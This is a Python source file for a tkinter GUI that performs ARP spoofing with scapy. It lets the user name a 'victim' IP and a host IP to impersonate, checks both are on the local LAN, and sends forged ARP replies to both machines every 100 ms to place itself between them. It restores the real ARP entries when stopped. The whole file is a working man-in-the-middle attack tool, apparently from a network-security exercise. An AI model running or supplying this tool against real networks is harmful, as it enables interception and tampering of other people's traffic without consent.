import tkinter as tk
import scapy.all as scapy 
from network_utils import dummyClassNetUtil
import ipaddress

class dummyClassARP(tk.Frame):
    def __init__(self, parent):
        super().__init__(parent, bg="#00ffff")

        self.running = False

        tk.Label(self, text="Test Frame ARP").pack(pady=12)

        # input for target IP
        tk.Label(self, text="Target IP (Victim):").pack(pady=5)
        self.target_ip = tk.Entry(self)
        self.target_ip.pack()

        # input for host (spoofed) IP
        tk.Label(self, text="Host IP (Spoofed IP):").pack(pady=5)
        self.host_ip = tk.Entry(self)
        self.host_ip.pack()

        # initialize variables
        self.target = None
        self.host = None
        self.interface = None
        self.target_mac = None
        self.host_mac = None

        #start button and stop button for the tool
        #stop button disabled at the beginning
        self.start_button = tk.Button(self, text="Start", command=self.start_arp)
        self.start_button.pack(pady=5)
        self.stop_button = tk.Button(self, text="Stop", command=self.stop_arp)
        self.stop_button.pack(pady=5)
        self.stop_button.config(state = tk.DISABLED)

        self.output = tk.Label(self, text="idle")
        self.output.pack(pady=12)

    # function for starting ARP spoofing
    def start_arp(self):

        # get input for target and host IPs
        self.target = self.target_ip.get().strip()
        self.host = self.host_ip.get().strip()

        # check both IPs are entered
        if not self.target or not self.host:
            self.output.config(text="enter both IPs")
            return

        # check if target IP is a valid IPv4 IP
        if not dummyClassNetUtil.validateIP(self.target):
            self.output.config(text="Invalid IP for target")
            return

        # check if host IP is a valid IPv4 IP
        if not dummyClassNetUtil.validateIP(self.host):
            self.output.config(text="Invalid IP for host")
            return

        # check if target and host IPs are different
        if self.target == self.host:
            self.output.config(text="Enter different IPs")
            return

        # get the interface for the target IP
        self.interface = dummyClassNetUtil.getInterfaceForIP(self.target)

        # check if the interface is retrieved successfully
        if self.interface is None:
            self.output.config(text="No suitable interface found")
            return

        # get the own IP for the interface
        tool_ip = dummyClassNetUtil.getOwnIP(self.interface)

        # check if the own IP is retrieved successfully
        if tool_ip is None:
            self.output.config(text="Cannot retrieve self IP")
            return

        # check if the input IPs are different from the self IP
        if tool_ip == self.target or tool_ip == self.host:
            self.output.config(text="Enter a different IP than the own IP")
            return

        # get the IPv4 network for the interface
        local_network = dummyClassNetUtil.getNetwork(self.interface)

        #check if the local network can be retrieved 
        if local_network is None:
            self.output.config(text="Could not retrieve the local network")
            return

        # check if the target IP is a network address
        if ipaddress.ip_address(self.target) == local_network.network_address:
            self.output.config(text="Target IP is a network address")
            return

        # check if the host IP is a network address
        if ipaddress.ip_address(self.host) == local_network.network_address:
            self.output.config(text="Host IP is a network address")
            return

        # check if the target IP is a broadcast address
        if ipaddress.ip_address(self.target) == local_network.broadcast_address:
            self.output.config(text="Target IP is a broadcast address")
            return

        # check if the host IP is a broadcast address
        if ipaddress.ip_address(self.host) == local_network.broadcast_address:
            self.output.config(text="Host IP is a broadcast address")
            return

        # check if the target is in the same LAN 
        if ipaddress.ip_address(self.target) not in local_network:
            self.output.config(text="Target not in the same LAN")
            return

        # check if the host is in the same LAN
        if ipaddress.ip_address(self.host) not in local_network:
            self.output.config(text="Host not in the same LAN")
            return

        # get the MAC address for the target and the host
        self.target_mac = dummyClassNetUtil.broadcastARP(self.target, self.interface)
        self.host_mac = dummyClassNetUtil.broadcastARP(self.host, self.interface)

        # check if the target MAC is retrieved
        if self.target_mac is None:
            self.output.config(text="Could not find target MAC")
            return

        # check if the host MAC is retrieved
        if self.host_mac is None:
            self.output.config(text="Could not find host MAC")
            return

        # change the running status of the program, disable input entry
        # disable the start button, enable the stop button
        self.running = True
        self.target_ip.config(state='disabled')
        self.host_ip.config(state='disabled')
        self.start_button.config(state = tk.DISABLED)
        self.stop_button.config(state = tk.NORMAL)
        self.output.config(text="running")

        # make a spoofed ARP reply packet for the target and the host
        target_spoofed_packet = scapy.ARP(op = 2, psrc = self.host, hwdst = self.target_mac, pdst = self.target)
        host_spoofed_packet = scapy.ARP(op = 2, psrc = self.target, hwdst = self.host_mac, pdst = self.host)

        # send spoofed packets
        self.send_spoofed_packets(target_spoofed_packet, host_spoofed_packet)
       

    # function for repeatedly sending the spoofed ARP packets
    def send_spoofed_packets(self, target_spoofed_packet, host_spoofed_packet):
        
        # stop when the application stops running
        if not self.running:
            return
        else: 
            # try sending the spoofed ARP packets
            # handle OSError exceptions by stopping the application and returning the input entries and buttons to their initial state
            try:
                scapy.sendp(target_spoofed_packet, iface = self.interface)
                scapy.sendp(host_spoofed_packet, iface = self.interface)
            except OSError:
                self.running = False
                self.output.config(text="Could not send spoofed packets")
                self.start_button.config(state=tk.NORMAL)
                self.stop_button.config(state=tk.DISABLED)
                self.target_ip.config(state='normal')
                self.host_ip.config(state='normal')
                return

            # repeat sending every 100 milliseconds
            self.after(100, self.send_spoofed_packets, target_spoofed_packet, host_spoofed_packet)

    # function for sending the correct ARP packets for a certain number of times
    def send_correct_packets(self, target_correct_packet, host_correct_packet, count):
        if count == 0:
            return
        else:
            # try sending the correct ARP packets
            # handle OSError exceptions by giving a warning output
            try:
                scapy.sendp(target_correct_packet, iface = self.interface)
                scapy.sendp(host_correct_packet, iface = self.interface)
            except OSError:
                self.output.config(text="Could not send restoration packets")
                return

            # repeat sending every 100 milliseconds
            self.after(100, self.send_correct_packets, target_correct_packet, host_correct_packet, count - 1)


    # function for stopping ARP spoofing
    def stop_arp(self):
        self.running = False

        # make a correct ARP reply packet for the target and the host
        target_correct_packet = scapy.ARP(op = 2, hwsrc = self.host_mac, psrc = self.host , hwdst = self.target_mac, pdst = self.target)
        host_correct_packet = scapy.ARP(op = 2, hwsrc = self.target_mac, psrc = self.target , hwdst = self.host_mac, pdst = self.host)

        # send the correct ARP packets 5 times
        self.send_correct_packets(target_correct_packet, host_correct_packet, 5)

        # enable input entries, disable the stop button and enable the start button
        self.target_ip.config(state='normal')
        self.host_ip.config(state='normal')
        self.stop_button.config(state = tk.DISABLED)
        self.start_button.config(state = tk.NORMAL)
        self.output.config(text="stopped")

        